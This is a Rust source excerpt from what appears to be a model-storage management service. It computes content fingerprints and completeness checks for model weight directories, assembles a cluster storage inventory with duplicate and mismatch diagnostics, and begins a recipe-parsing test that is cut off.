    let mut first_safetensors: Option<PathBuf> = None;
    let mut has_config_json = false;
    let mut has_flare_marker = false;
    if let Ok(entries) = fs::read_dir(&dir.path) {
        let mut safetensors: Vec<PathBuf> = Vec::new();
        for e in entries.flatten() {
            let p = e.path();
            let Some(name) = p.file_name().and_then(|s| s.to_str()) else {
                continue;
            };
            if name == "config.json" {
                has_config_json = true;
            } else if name == "publisher.json"
                || name == ".flare-verified.json"
                || name.ends_with(".flare")
            {
                has_flare_marker = true;
            } else if name.ends_with(".safetensors") && !name.contains("-of-") {
                safetensors.push(p);
            }
        }
        safetensors.sort();
        first_safetensors = safetensors
            .iter()
            .find(|p| p.file_name().and_then(|s| s.to_str()) == Some("model.safetensors"))
            .cloned()
            .or_else(|| safetensors.into_iter().next());
    }
    let repo_looks_flare = dir
        .repository
        .as_deref()
        .is_some_and(|r| looks_like_flare_core_repo(r, dir.revision.as_deref().unwrap_or("")))
        || dir.dir_name.to_ascii_lowercase().contains("flare");

    if is_cores_tier || has_flare_marker || (repo_looks_flare && first_safetensors.is_some()) {
        ("flare_core", first_safetensors)
    } else if has_config_json {
        ("ignition_checkpoint", None)
    } else {
        ("unknown", first_safetensors)
    }
}

const FP_MAX_DEPTH: usize = 4;
const FP_MAX_ENTRIES: usize = 4096;
const FP_MAX_META_BYTES: u64 = 2 * 1024 * 1024;
const FP_METADATA_FILES: &[&str] = &[
    "config.json",
    "model.safetensors.index.json",
    "publisher.json",
    ".flare-verified.json",
    "tokenizer_config.json",
    "generation_config.json",
];

/// Fast content-addressed fingerprint and on-disk completeness check for a local model/core dir.
///
/// Never reads multi-GB weight payloads: hashes the whitelisted metadata files
/// (`FP_METADATA_FILES`, capped at 2 MiB each) plus the sorted manifest of weight shard names and
/// byte sizes (`<10ms` even on 400 GB checkpoints). Equality indicates identical whitelisted
/// metadata and shard sizes (not arbitrary auxiliary files like READMEs).
#[derive(Clone, Debug, Default, Serialize, PartialEq, Eq)]
pub struct CoreFingerprint {
    /// Full 64-hex SHA-256 over metadata file contents + sorted weight shard `(rel_path, bytes)`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub fingerprint: Option<String>,
    /// Full 64-hex SHA-256 over sorted non-empty weight shard `(basename, bytes)` — matches
    /// Orbit's per-node `CoreEntry.files` manifest without requiring extra SSH calls.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub shard_fingerprint: Option<String>,
    /// Number of weight/core files discovered (`.safetensors`, `.flare`, `.gguf`, `.bin`, `.pt`, `.pth`).
    pub weight_files: usize,
    /// Number of small metadata files hashed.
    pub metadata_files: usize,
    /// True when the directory contains partial markers, missing/zero-byte shards, or corrupt index JSON.
    pub incomplete: bool,
    /// Human-readable reasons when `incomplete` is true.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub incomplete_reasons: Vec<String>,
    /// True if directory walking stopped at the safety entry cap (`FP_MAX_ENTRIES`).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub scan_truncated: bool,
}

fn is_weight_filename(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if lower.ends_with(".index.json") {
        return false;
    }
    lower.ends_with(".safetensors")
        || lower.ends_with(".flare")
        || lower.ends_with(".gguf")
        || lower.ends_with(".bin")
        || lower.ends_with(".pt")
        || lower.ends_with(".pth")
}

fn is_incomplete_marker(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    lower.ends_with(".incomplete")
        || lower.ends_with(".part")
        || lower.ends_with(".tmp")
        || lower.ends_with(".aria2")
        || lower.ends_with(".crdownload")
}

/// Parse Hugging Face sharded weight names like `model-00001-of-00008.safetensors`
/// into `(stem="model", index=1, total=8)`.
fn parse_shard_sequence(name: &str) -> Option<(String, u32, u32)> {
    let stem = name.strip_suffix(".safetensors")?;
    let (prefix, total_s) = stem.rsplit_once("-of-")?;
    let (base, idx_s) = prefix.rsplit_once('-')?;
    if base.is_empty()
        || idx_s.is_empty()
        || total_s.is_empty()
        || !idx_s.bytes().all(|b| b.is_ascii_digit())
        || !total_s.bytes().all(|b| b.is_ascii_digit())
    {
        return None;
    }
    let idx: u32 = idx_s.parse().ok()?;
    let total: u32 = total_s.parse().ok()?;
    if !(2..=1024).contains(&total) || idx == 0 || idx > total {
        return None;
    }
    Some((base.to_owned(), idx, total))
}

fn hex_digest(hasher: Sha256) -> String {
    let digest = hasher.finalize();
    let mut out = String::with_capacity(64);
    for b in digest {
        use std::fmt::Write as _;
        let _ = write!(out, "{b:02x}");
    }
    out
}

fn compute_shard_manifest_hash(domain: &[u8], entries: &[(String, u64)]) -> Option<String> {
    if entries.is_empty() {
        return None;
    }
    let mut sorted = entries.to_vec();
    sorted.sort();
    let mut h = Sha256::new();
    h.update(domain);
    for (name, size) in sorted {
        h.update((name.len() as u64).to_le_bytes());
        h.update(name.as_bytes());
        h.update([0u8]);
        h.update(size.to_le_bytes());
    }
    Some(hex_digest(h))
}

/// Compute a fast shard-manifest SHA-256 from Orbit's `CoreEntry.files` metadata.
///
/// Uses the exact same `"chaldea-shards-v1\n"` domain and sorted `(basename, size)` encoding as
/// [`compute_dir_fingerprint`] when weight files are present so local staging/cold directories
/// match Orbit hot caches directly without extra SSH probes.
pub fn compute_orbit_shard_fingerprint(files: &[crate::flare::CoreFile]) -> Option<String> {
    let mut weight_entries: Vec<(String, u64)> = Vec::new();
    let mut all_entries: Vec<(String, u64)> = Vec::new();
    for f in files {
        if f.size == 0 {
            continue;
        }
        let base = Path::new(&f.name)
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or(&f.name)
            .to_owned();
        if base.is_empty() {
            continue;
        }
        if is_weight_filename(&base) {
            weight_entries.push((base.clone(), f.size));
        }
        all_entries.push((base, f.size));
    }
    if !weight_entries.is_empty() {
        compute_shard_manifest_hash(b"chaldea-shards-v1\n", &weight_entries)
    } else {
        compute_shard_manifest_hash(b"chaldea-orbit-files-v1\n", &all_entries)
    }
}

fn read_bounded_file(path: &Path, max_bytes: u64) -> Option<(Vec<u8>, bool)> {
    let f = fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    let mut limited = f.take(max_bytes.saturating_add(1));
    limited.read_to_end(&mut buf).ok()?;
    let oversized = buf.len() as u64 > max_bytes;
    if oversized {
        buf.truncate(max_bytes as usize);
    }
    Some((buf, oversized))
}

/// Compute a fast content-addressed fingerprint and completeness report for a local model/core dir.
pub fn compute_dir_fingerprint(dir: &Path) -> CoreFingerprint {
    let mut fp = CoreFingerprint::default();
    let mut meta_files: Vec<(String, PathBuf, u64)> = Vec::new();
    // (rel_path, basename, size)
    let mut weight_shards: Vec<(String, String, u64)> = Vec::new();
    let mut top_level_sizes: BTreeMap<String, u64> = BTreeMap::new();
    let mut incomplete_markers = 0usize;
    let mut has_sidecar = false;
    let mut total_regular_bytes = 0u64;
    let mut visited = 0usize;

    // (abs_path, rel_prefix, depth, in_cache_dir)
    let mut stack: Vec<(PathBuf, String, usize, bool)> =
        vec![(dir.to_path_buf(), String::new(), 0, false)];

    while let Some((cur_dir, rel_prefix, depth, in_cache)) = stack.pop() {
        let Ok(entries) = fs::read_dir(&cur_dir) else {
            continue;
        };
        for entry in entries.flatten() {
            visited += 1;
            if visited > FP_MAX_ENTRIES {
                fp.scan_truncated = true;
                break;
            }
            let path = entry.path();
            let Ok(meta) = fs::symlink_metadata(&path) else {
                continue;
            };
            if meta.file_type().is_symlink() {
                continue;
            }
            let Some(name) = path.file_name().and_then(|s| s.to_str()) else {
                continue;
            };
            let rel = if rel_prefix.is_empty() {
                name.to_owned()
            } else {
                format!("{rel_prefix}/{name}")
            };

            if meta.is_dir() {
                if name == ".git" {
                    continue;
                }
                if name == ".cache" || in_cache {
                    if depth >= FP_MAX_DEPTH {
                        fp.scan_truncated = true;
                        continue;
                    }
                    stack.push((path, rel, depth + 1, true));
                } else if !name.starts_with('.') {
                    if depth >= FP_MAX_DEPTH {
                        fp.scan_truncated = true;
                        continue;
                    }
                    stack.push((path, rel, depth + 1, false));
                }
                continue;
            }

            if !meta.is_file() {
                continue;
            }
            let len = meta.len();
            if is_incomplete_marker(name) {
                incomplete_markers += 1;
                continue;
            }
            if in_cache {
                continue;
            }

            total_regular_bytes = total_regular_bytes.saturating_add(len);
            if depth == 0 {
                top_level_sizes.insert(name.to_owned(), len);
                if name == SIDECAR_FILE {
                    has_sidecar = true;
                }
                if FP_METADATA_FILES.contains(&name) {
                    meta_files.push((rel.clone(), path.clone(), len));
                }
            }
            if is_weight_filename(name) {
                weight_shards.push((rel, name.to_owned(), len));
            }
        }
        if fp.scan_truncated {
            break;
        }
    }

    meta_files.sort_by(|a, b| a.0.cmp(&b.0));
    weight_shards.sort_by(|a, b| a.0.cmp(&b.0));

    fp.metadata_files = meta_files.len();
    fp.weight_files = weight_shards.len();

    if incomplete_markers > 0 {
        fp.incomplete_reasons.push(format!(
            "contains {incomplete_markers} partial/incomplete download file(s)"
        ));
    }

    for (rel, _, size) in &weight_shards {
        if *size == 0 {
            fp.incomplete_reasons
                .push(format!("zero-byte weight file: {rel}"));
        }
    }

    // Validate `model.safetensors.index.json` shard references when present.
    let mut index_checked_shards = false;
    if let Some((_, idx_path, _)) = meta_files
        .iter()
        .find(|(rel, _, _)| rel == "model.safetensors.index.json")
    {
        match read_bounded_file(idx_path, FP_MAX_META_BYTES) {
            Some((_, true)) => {
                fp.incomplete_reasons
                    .push("model.safetensors.index.json exceeds 2 MiB metadata limit".to_owned());
            }
            Some((bytes, false)) => match serde_json::from_slice::<Value>(&bytes) {
                Ok(doc) => {
                    if let Some(wmap) = doc.get("weight_map").and_then(Value::as_object) {
                        index_checked_shards = true;
                        let mut referenced = BTreeSet::new();
                        let mut invalid_ref = false;
                        for v in wmap.values() {
                            if let Some(fname) = v.as_str() {
                                if fname.is_empty()
                                    || fname.contains('/')
                                    || fname.contains('\\')
                                    || fname.contains("..")
                                    || fname.contains('\0')
                                {
                                    invalid_ref = true;
                                } else {
                                    referenced.insert(fname.to_owned());
                                }
                            }
                        }
                        if invalid_ref {
                            fp.incomplete_reasons.push(
                                "model.safetensors.index.json references invalid shard path"
                                    .to_owned(),
                            );
                        }
                        let missing: Vec<&String> = referenced
                            .iter()
                            .filter(|fname| {
                                top_level_sizes.get(*fname).copied().unwrap_or(0) == 0
                                    && !weight_shards
                                        .iter()
                                        .any(|(_, base, sz)| base == *fname && *sz > 0)
                            })
                            .collect();
                        if !missing.is_empty() {
                            let sample: Vec<&str> =
                                missing.iter().take(3).map(|s| s.as_str()).collect();
                            let more = if missing.len() > 3 {
                                format!(" (+{} more)", missing.len() - 3)
                            } else {
                                String::new()
                            };
                            fp.incomplete_reasons.push(format!(
                                "missing {}/{} shard(s) from index: {}{}",
                                missing.len(),
                                referenced.len(),
                                sample.join(", "),
                                more
                            ));
                        }
                    }
                }
                Err(_) => {
                    fp.incomplete_reasons
                        .push("corrupt or truncated model.safetensors.index.json".to_owned());
                }
            },
            None => {
                fp.incomplete_reasons
                    .push("unreadable model.safetensors.index.json".to_owned());
            }
        }
    }

    // Validate sharded `*-00001-of-0000N.safetensors` sequences even when index.json is absent.
    if !index_checked_shards {
        let mut seqs: BTreeMap<(String, String, u32), BTreeSet<u32>> = BTreeMap::new();
        for (rel, base, size) in &weight_shards {
            if *size == 0 {
                continue;
            }
            if let Some((stem, idx, total)) = parse_shard_sequence(base) {
                let parent = rel
                    .rsplit_once('/')
                    .map(|(p, _)| p.to_owned())
                    .unwrap_or_default();
                seqs.entry((parent, stem, total)).or_default().insert(idx);
            }
        }
        for ((_, stem, total), seen) in seqs {
            if (seen.len() as u32) < total {
                let missing = total.saturating_sub(seen.len() as u32);
                fp.incomplete_reasons.push(format!(
                    "missing {missing}/{total} shard(s) in {stem} sequence"
                ));
            }
        }
    }

    if weight_shards.is_empty()
        && !fp.scan_truncated
        && (!meta_files.is_empty() || has_sidecar || total_regular_bytes > 0)
    {
        fp.incomplete_reasons
            .push("no weight or core files found (.safetensors/.flare/.gguf/.bin)".to_owned());
    }

    fp.incomplete = !fp.incomplete_reasons.is_empty();

    if !fp.scan_truncated {
        let non_empty_shards: Vec<(String, u64)> = weight_shards
            .iter()
            .filter(|(_, _, sz)| *sz > 0)
            .map(|(_, base, sz)| (base.clone(), *sz))
            .collect();
        fp.shard_fingerprint =
            compute_shard_manifest_hash(b"chaldea-shards-v1\n", &non_empty_shards);

        if !meta_files.is_empty() || !weight_shards.is_empty() {
            let mut h = Sha256::new();
            h.update(b"chaldea-core-fp-v1\n");
            for (rel, path, size) in &meta_files {
                h.update(b"M\0");
                h.update((rel.len() as u64).to_le_bytes());
                h.update(rel.as_bytes());
                h.update([0u8]);
                match read_bounded_file(path, FP_MAX_META_BYTES) {
                    Some((bytes, false)) => {
                        h.update(b"D");
                        h.update((bytes.len() as u64).to_le_bytes());
                        h.update(&bytes);
                    }
                    _ => {
                        h.update(b"O");
                        h.update(size.to_le_bytes());
                    }
                }
            }
            for (rel, _, size) in &weight_shards {
                h.update(b"W\0");
                h.update((rel.len() as u64).to_le_bytes());
                h.update(rel.as_bytes());
                h.update([0u8]);
                h.update(size.to_le_bytes());
            }
            fp.fingerprint = Some(hex_digest(h));
        }
    }

    fp
}

struct ScannedInventoryItem {
    tier: &'static str,
    dir: LocalModelDir,
    kind: &'static str,
    promotable: Option<PathBuf>,
    fp: CoreFingerprint,
    downloading: bool,
}

impl ScannedInventoryItem {
    fn to_json(&self) -> Value {
        json!({
            "dir_name": self.dir.dir_name,
            "path": self.dir.path,
            "bytes": self.dir.bytes,
            "kind": self.kind,
            "repository": self.dir.repository,
            "revision": self.dir.revision,
            "source": self.dir.source,
            "promotable_core_path": self.promotable,
            "fingerprint": self.fp.fingerprint,
            "shard_fingerprint": self.fp.shard_fingerprint,
            "weight_files": self.fp.weight_files,
            "metadata_files": self.fp.metadata_files,
            "incomplete": self.fp.incomplete,
            "incomplete_reasons": self.fp.incomplete_reasons,
            "scan_truncated": self.fp.scan_truncated,
            "downloading": self.downloading,
        })
    }
}

struct OrbitMatrixRow {
    display_name: String,
    per_node: BTreeMap<String, Value>,
    saved_groups: Vec<String>,
    /// Per-node `(bytes, verified, shard_fingerprint)` across reachable nodes.
    node_stats: BTreeMap<String, (u64, bool, Option<String>)>,
}

struct OrbitCoreMatch {
    core_key: String,
    display_name: String,
    nodes: Vec<String>,
    bytes_per_node: u64,
    all_verified: bool,
}

fn analyze_orbit_consistency(row: &OrbitMatrixRow) -> (bool, Vec<String>, Option<String>, bool) {
    let mut reasons = Vec::new();
    let mut distinct_fps: BTreeSet<&str> = BTreeSet::new();
    let mut distinct_bytes: BTreeSet<u64> = BTreeSet::new();
    let mut any_verified = false;
    let mut any_unverified = false;
    let mut missing_fp = false;

    for (bytes, verified, fp) in row.node_stats.values() {
        distinct_bytes.insert(*bytes);
        if *verified {
            any_verified = true;
        } else {
            any_unverified = true;
        }
        match fp.as_deref() {
            Some(s) => {
                distinct_fps.insert(s);
            }
            None => missing_fp = true,
        }
    }

    if row.node_stats.len() >= 2 {
        if distinct_fps.len() > 1 {
            reasons.push("shard manifest differs across nodes".to_owned());
        } else if missing_fp && !distinct_fps.is_empty() {
            reasons.push("shard file list missing on some nodes".to_owned());
        }
        if distinct_bytes.len() > 1 {
            reasons.push("cached byte size differs across nodes".to_owned());
        }
        if any_verified && any_unverified {
            reasons.push("verification state differs across nodes (some unverified)".to_owned());
        }
    }

    let consistent = reasons.is_empty();
    let consensus_fp = if consistent && !missing_fp && distinct_fps.len() == 1 {
        distinct_fps.into_iter().next().map(str::to_owned)
    } else {
        None
    };
    let all_verified = any_verified && !any_unverified;
    (consistent, reasons, consensus_fp, all_verified)
}

/// Unified cluster storage & model inventory (`GET /api/catalog/inventory`):
/// shows cold storage (`models_dir`, e.g. NFS for Ignition + archived cores), controller local
/// `cores_dir`, per-Spark hot local NVMe Orbit caches (`flare orbit cores`), a cross-node
/// `by_core` matrix, fast content-addressed fingerprints, and inventory diagnostics (cross-Spark
/// mismatches, redundant duplicates / cold-hot mirrors, and incomplete downloads).
pub async fn get_storage_inventory(app: &App) -> Value {
    let models_dir = app.config.catalog.models_dir.clone();
    let cores_dir = app.config.catalog.effective_cores_dir();
    let flare_core_cache = CatalogConfig::flare_core_cache_dir();

    let (active_dl_dir, active_orbit_push_nodes) = {
        let (current, _) = app.catalog.download_snapshot();
        match current.filter(|j| j.state == DownloadState::Running) {
            Some(job) => {
                let dir = if job.mode == DownloadMode::OrbitPush {
                    None
                } else {
                    Some(job.target_dir)
                };
                let push_nodes: BTreeSet<String> = if job.mode == DownloadMode::OrbitPush {
                    job.target_nodes.into_iter().collect()
                } else {
                    BTreeSet::new()
                };
                (dir, push_nodes)
            }
            None => (None, BTreeSet::new()),
        }
    };

    let models_dir_scan = models_dir.clone();
    let cores_dir_scan = cores_dir.clone();
    let active_dl_scan = active_dl_dir.clone();
    let (cold_scan, hot_local_scan) = tokio::task::spawn_blocking(move || {
        let cold_disk = statvfs_bytes(&models_dir_scan);
        let cold_net = is_network_fs(&models_dir_scan);
        let cold_items: Vec<ScannedInventoryItem> = scan_local_dirs(&models_dir_scan)
            .into_iter()
            .map(|d| {
                let (kind, promotable) = classify_local_dir(&d, false);
                let fp = compute_dir_fingerprint(&d.path);
                let downloading = active_dl_scan.as_ref().is_some_and(|p| {
                    p == &d.path
                        || matches!(
                            (fs::canonicalize(p), fs::canonicalize(&d.path)),
                            (Ok(a), Ok(b)) if a == b
                        )
                });
                ScannedInventoryItem {
                    tier: "cold_storage",
                    dir: d,
                    kind,
                    promotable,
                    fp,
                    downloading,
                }
            })
            .collect();

        let local_disk = statvfs_bytes(&cores_dir_scan);
        let local_net = is_network_fs(&cores_dir_scan);
        let same_tier_dir = cores_dir_scan == models_dir_scan
            || match (
                fs::canonicalize(&cores_dir_scan),
                fs::canonicalize(&models_dir_scan),
            ) {
                (Ok(a), Ok(b)) => a == b,
                _ => false,
            };
        let local_core_items: Vec<ScannedInventoryItem> = if same_tier_dir {
            Vec::new()
        } else {
            scan_local_dirs(&cores_dir_scan)
                .into_iter()
                .map(|d| {
                    let (kind, promotable) = classify_local_dir(&d, true);
                    let fp = compute_dir_fingerprint(&d.path);
                    let downloading = active_dl_scan.as_ref().is_some_and(|p| {
                        p == &d.path
                            || matches!(
                                (fs::canonicalize(p), fs::canonicalize(&d.path)),
                                (Ok(a), Ok(b)) if a == b
                            )
                    });
                    ScannedInventoryItem {
                        tier: "local_cores_dir",
                        dir: d,
                        kind,
                        promotable,
                        fp,
                        downloading,
                    }
                })
                .collect()
        };
        (
            (cold_disk, cold_net, cold_items),
            (local_disk, local_net, local_core_items),
        )
    })
    .await
    .unwrap_or_else(|_| {
        (
            ((None, None), None, Vec::new()),
            ((None, None), None, Vec::new()),
        )
    });

    let ((cold_total, cold_free), cold_net, cold_items) = cold_scan;
    let ((local_total, local_free), local_net, local_core_items) = hot_local_scan;

    let orbit_cores = app.cores().await.ok();
    let orbit_ls = app.ls().await.ok();

    let mut nodes_json = Vec::new();
    // Cross-node matrix keyed by unique Orbit cache core name (`c.name`) so two models with a
    // generic filename like `model.safetensors` never collide.
    let mut matrix: BTreeMap<String, OrbitMatrixRow> = BTreeMap::new();
    let mut incomplete_items: Vec<Value> = Vec::new();

    if let Some(cores_doc) = &orbit_cores {
        for node in &cores_doc.nodes {
            let used_bytes: u64 = node.cores.iter().map(|c| c.bytes).sum();
            let mut node_cores = Vec::new();
            for c in &node.cores {
                let display_name = c
                    .files
                    .first()
                    .map(|f| f.name.clone())
                    .unwrap_or_else(|| c.name.clone());
                let shard_fp = compute_orbit_shard_fingerprint(&c.files);
                let saved_groups: Vec<String> = orbit_ls
                    .as_ref()
                    .map(|l| {
                        l.saved
                            .iter()
                            .filter(|s| {
                                s.nodes.contains(&node.name)
                                    && (s.core.contains(&c.name)
                                        || c.files.iter().any(|f| s.core.contains(&f.name)))
                            })
                            .map(|s| s.name.clone())
                            .collect()
                    })
                    .unwrap_or_default();
                let entry = matrix
                    .entry(c.name.clone())
                    .or_insert_with(|| OrbitMatrixRow {
                        display_name: display_name.clone(),
                        per_node: BTreeMap::new(),
                        saved_groups: Vec::new(),
                        node_stats: BTreeMap::new(),
                    });
                entry.per_node.insert(
                    node.name.clone(),
                    json!({
                        "cache_name": c.name,
                        "bytes": c.bytes,
                        "verified": c.verified,
                        "shard_fingerprint": shard_fp,
                    }),
                );
                if node.reachable {
                    entry
                        .node_stats
                        .insert(node.name.clone(), (c.bytes, c.verified, shard_fp.clone()));
                    if !c.verified || c.bytes == 0 {
                        let mut reasons = Vec::new();
                        if !c.verified {
                            reasons.push("Orbit core verification failed or incomplete".to_owned());
                        }
                        if c.bytes == 0 {
                            reasons.push("Orbit core reports 0 bytes on disk".to_owned());
                        }
                        incomplete_items.push(json!({
                            "tier": "orbit_cache",
                            "node": node.name,
                            "core": c.name,
                            "display_name": display_name,
                            "bytes": c.bytes,
                            "downloading": active_orbit_push_nodes.contains(&node.name),
                            "reasons": reasons,
                        }));
                    }
                }
                for g in &saved_groups {
                    if !entry.saved_groups.contains(g) {
                        entry.saved_groups.push(g.clone());
                    }
                }
                node_cores.push(json!({
                    "name": c.name,
                    "display_name": display_name,
                    "bytes": c.bytes,
                    "verified": c.verified,
                    "shard_fingerprint": shard_fp,
                    "files": c.files,
                    "saved_groups": saved_groups,
                }));
            }
            nodes_json.push(json!({
                "name": node.name,
                "reachable": node.reachable,
                "error": node.error,
                "free_bytes": node.free_bytes,
                "used_bytes": used_bytes,
                "core_count": node.cores.len(),
                "cores": node_cores,
            }));
        }
    }

    let mut cross_node_mismatches: Vec<Value> = Vec::new();
    let mut orbit_by_shard_fp: BTreeMap<String, Vec<OrbitCoreMatch>> = BTreeMap::new();
    let mut by_core: Vec<Value> = Vec::new();

    for (core_key, row) in matrix {
        let (consistent, mismatch_reasons, consensus_fp, all_verified) =
            analyze_orbit_consistency(&row);
        let node_names: Vec<String> = row.per_node.keys().cloned().collect();
        if !consistent {
            cross_node_mismatches.push(json!({
                "core": core_key,
                "display_name": row.display_name,
                "nodes": node_names,
                "reasons": mismatch_reasons,
                "per_node": row.per_node,
            }));
        }
        if let Some(ref fp) = consensus_fp {
            let sample_bytes = row.node_stats.values().next().map_or(0, |(b, _, _)| *b);
            orbit_by_shard_fp
                .entry(fp.clone())
                .or_default()
                .push(OrbitCoreMatch {
                    core_key: core_key.clone(),
                    display_name: row.display_name.clone(),
                    nodes: node_names.clone(),
                    bytes_per_node: sample_bytes,
                    all_verified,
                });
        }
        by_core.push(json!({
            "name": core_key,
            "display_name": row.display_name,
            "nodes": node_names,
            "per_node": row.per_node,
            "saved_groups": row.saved_groups,
            "consistent": consistent,
            "mismatch_reasons": mismatch_reasons,
            "shard_fingerprint": consensus_fp,
        }));
    }

    // Collect incomplete local directories.
    for item in cold_items.iter().chain(local_core_items.iter()) {
        if item.fp.incomplete {
            incomplete_items.push(json!({
                "tier": item.tier,
                "dir_name": item.dir.dir_name,
                "path": item.dir.path,
                "bytes": item.dir.bytes,
                "downloading": item.downloading,
                "reasons": item.fp.incomplete_reasons,
            }));
        }
    }

    // 1. Verified content-identical duplicates across local directories (`cold_storage` + `local_cores_dir`).
    let mut duplicates: Vec<Value> = Vec::new();
    let mut counted_reclaimable: BTreeSet<PathBuf> = BTreeSet::new();
    let mut reclaimable_bytes = 0u64;
    let mut redundant_duplicates_count = 0usize;
    let mut cold_hot_mirrors_count = 0usize;

    let mut local_by_fp: BTreeMap<&str, Vec<&ScannedInventoryItem>> = BTreeMap::new();
    for item in cold_items.iter().chain(local_core_items.iter()) {
        if !item.fp.incomplete
            && let Some(ref fp) = item.fp.fingerprint
        {
            local_by_fp.entry(fp.as_str()).or_default().push(item);
        }
    }
    for (fp, group) in local_by_fp {
        if group.len() < 2 {
            continue;
        }
        // Keep the cold_storage copy if one exists (so hot local_cores_dir is the reclaimable copy),
        // otherwise keep the first item deterministically.
        let keep_idx = group
            .iter()
            .position(|it| it.tier == "cold_storage")
            .unwrap_or(0);
        let mut group_reclaim = 0u64;
        for (i, it) in group.iter().enumerate() {
            if i != keep_idx && counted_reclaimable.insert(it.dir.path.clone()) {
                group_reclaim = group_reclaim.saturating_add(it.dir.bytes);
            }
        }
        reclaimable_bytes = reclaimable_bytes.saturating_add(group_reclaim);
        redundant_duplicates_count += 1;
        let copies: Vec<Value> = group
            .iter()
            .map(|it| {
                json!({
                    "tier": it.tier,
                    "dir_name": it.dir.dir_name,
                    "path": it.dir.path,
                    "bytes": it.dir.bytes,
                })
            })
            .collect();
        duplicates.push(json!({
            "kind": "redundant_local",
            "match_basis": "content_fingerprint",
            "fingerprint": fp,
            "reclaimable_bytes": group_reclaim,
            "copies": copies,
        }));
    }

    // 2. Local staging (`local_cores_dir`) copies already verified in Orbit hot NVMe caches.
    for item in &local_core_items {
        if item.fp.incomplete {
            continue;
        }
        let Some(ref sfp) = item.fp.shard_fingerprint else {
            continue;
        };
        let Some(orbit_matches) = orbit_by_shard_fp.get(sfp) else {
            continue;
        };
        let verified_matches: Vec<&OrbitCoreMatch> =
            orbit_matches.iter().filter(|m| m.all_verified).collect();
        if verified_matches.is_empty() {
            continue;
        }
        let extra = if counted_reclaimable.insert(item.dir.path.clone()) {
            item.dir.bytes
        } else {
            0
        };
        if extra == 0 {
            // Already flagged as a redundant local copy (e.g., identical copy exists in cold_storage).
            continue;
        }
        reclaimable_bytes = reclaimable_bytes.saturating_add(extra);
        redundant_duplicates_count += 1;
        let mut copies = vec![json!({
            "tier": "local_cores_dir",
            "dir_name": item.dir.dir_name,
            "path": item.dir.path,
            "bytes": item.dir.bytes,
        })];
        for m in verified_matches {
            copies.push(json!({
                "tier": "orbit_cache",
                "core": m.core_key,
                "display_name": m.display_name,
                "nodes": m.nodes,
                "bytes": m.bytes_per_node,
                "verified": m.all_verified,
            }));
        }
        duplicates.push(json!({
            "kind": "staged_also_in_orbit",
            "match_basis": "shard_manifest",
            "shard_fingerprint": sfp,
            "reclaimable_bytes": extra,
            "copies": copies,
        }));
    }

    // 3. Cold-storage (NFS) <-> Orbit hot NVMe verified mirrors (informational: confirms cold backup).
    for item in &cold_items {
        if item.fp.incomplete {
            continue;
        }
        let Some(ref sfp) = item.fp.shard_fingerprint else {
            continue;
        };
        let Some(orbit_matches) = orbit_by_shard_fp.get(sfp) else {
            continue;
        };
        cold_hot_mirrors_count += 1;
        let mut copies = vec![json!({
            "tier": "cold_storage",
            "dir_name": item.dir.dir_name,
            "path": item.dir.path,
            "bytes": item.dir.bytes,
        })];
        for m in orbit_matches {
            copies.push(json!({
                "tier": "orbit_cache",
                "core": m.core_key,
                "display_name": m.display_name,
                "nodes": m.nodes,
                "bytes": m.bytes_per_node,
                "verified": m.all_verified,
            }));
        }
        duplicates.push(json!({
            "kind": "cold_hot_mirror",
            "match_basis": "shard_manifest",
            "shard_fingerprint": sfp,
            "reclaimable_bytes": 0,
            "copies": copies,
        }));
    }

    let cold_items_json: Vec<Value> = cold_items
        .iter()
        .map(ScannedInventoryItem::to_json)
        .collect();
    let local_core_items_json: Vec<Value> = local_core_items
        .iter()
        .map(ScannedInventoryItem::to_json)
        .collect();

    json!({
        "cold_storage": {
            "path": models_dir,
            "is_network_fs": cold_net,
            "disk_total_bytes": cold_total,
            "disk_free_bytes": cold_free,
            "items": cold_items_json,
        },
        "local_cores_dir": {
            "path": cores_dir,
            "is_network_fs": local_net,
            "disk_total_bytes": local_total,
            "disk_free_bytes": local_free,
            "items": local_core_items_json,
        },
        "flare_core_cache": flare_core_cache,
        "nodes": nodes_json,
        "by_core": by_core,
        "diagnostics": {
            "cross_node_mismatches": cross_node_mismatches,
            "duplicates": duplicates,
            "incomplete": incomplete_items,
            "reclaimable_bytes": reclaimable_bytes,
            "summary": {
                "cross_node_mismatches": cross_node_mismatches.len(),
                "redundant_duplicates": redundant_duplicates_count,
                "cold_hot_mirrors": cold_hot_mirrors_count,
                "incomplete_items": incomplete_items.len(),
                "reclaimable_bytes": reclaimable_bytes,
            }
        }
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_real_upstream_recipe_patterns_and_diffs_forks() {
        let mut qwen_files = BTreeMap::new();
        qwen_files.insert(
            "checkpoint_schema.py".into(),
            r#"
MODEL_ID = "nvidia/Qwen3.8-Flash-Next-FP4-Local"
REVISION = "b9ce18a6887e18c089fdea8509a33e63429a3300"
ARCHITECTURE = "Qwen4ExpForConditionalGeneration"
CONFIG_SHA256 = "b50dbc52a0c83b0cd2a44a372c1fb6b5e0e6827d22f2611c97d4d030f92f6b28"
PLE_PREFIX = "model.language_model.layers.1.ple.ple_embedding"
"#
            .into(),
        );
        qwen_files.insert(
            "recipe.py".into(),
            r#"
RECIPE = Recipe(
    name="qwen38",
    served_model_name="Qwen3.8-Flash-Next",
    checkpoints=(
        Checkpoint(
            alias="qwen3.8-flash-next",
            repository=MODEL_ID,
            revision=REVISION,
            architecture=ARCHITECTURE,
            stored_bytes=98_000_000_000,
            device_bytes=70_000_000_000 + 2 << 30,
        ),
    ),
    context=262144,
    ranks=MappingProxyType({
        1: _costs(1),
        2: _costs(2),
        4: _costs(4),
    }),
)
"#
            .into(),
        );
        let qwen = parse_recipe_folder(&qwen_files);
        assert_eq!(qwen.len(), 1);
        assert_eq!(qwen[0].recipe, "qwen38");
        assert_eq!(qwen[0].repository, "nvidia/Qwen3.8-Flash-Next-FP4-Local");
        assert_eq!(qwen[0].revision, "b9ce18a6887e18c089fdea8509a33e63429a3300");
        assert_eq!(qwen[0].tp_sizes, vec![1, 2, 4]);
        assert!(qwen[0].has_engram);
        assert_eq!(
            qwen[0].config_sha256.as_deref(),
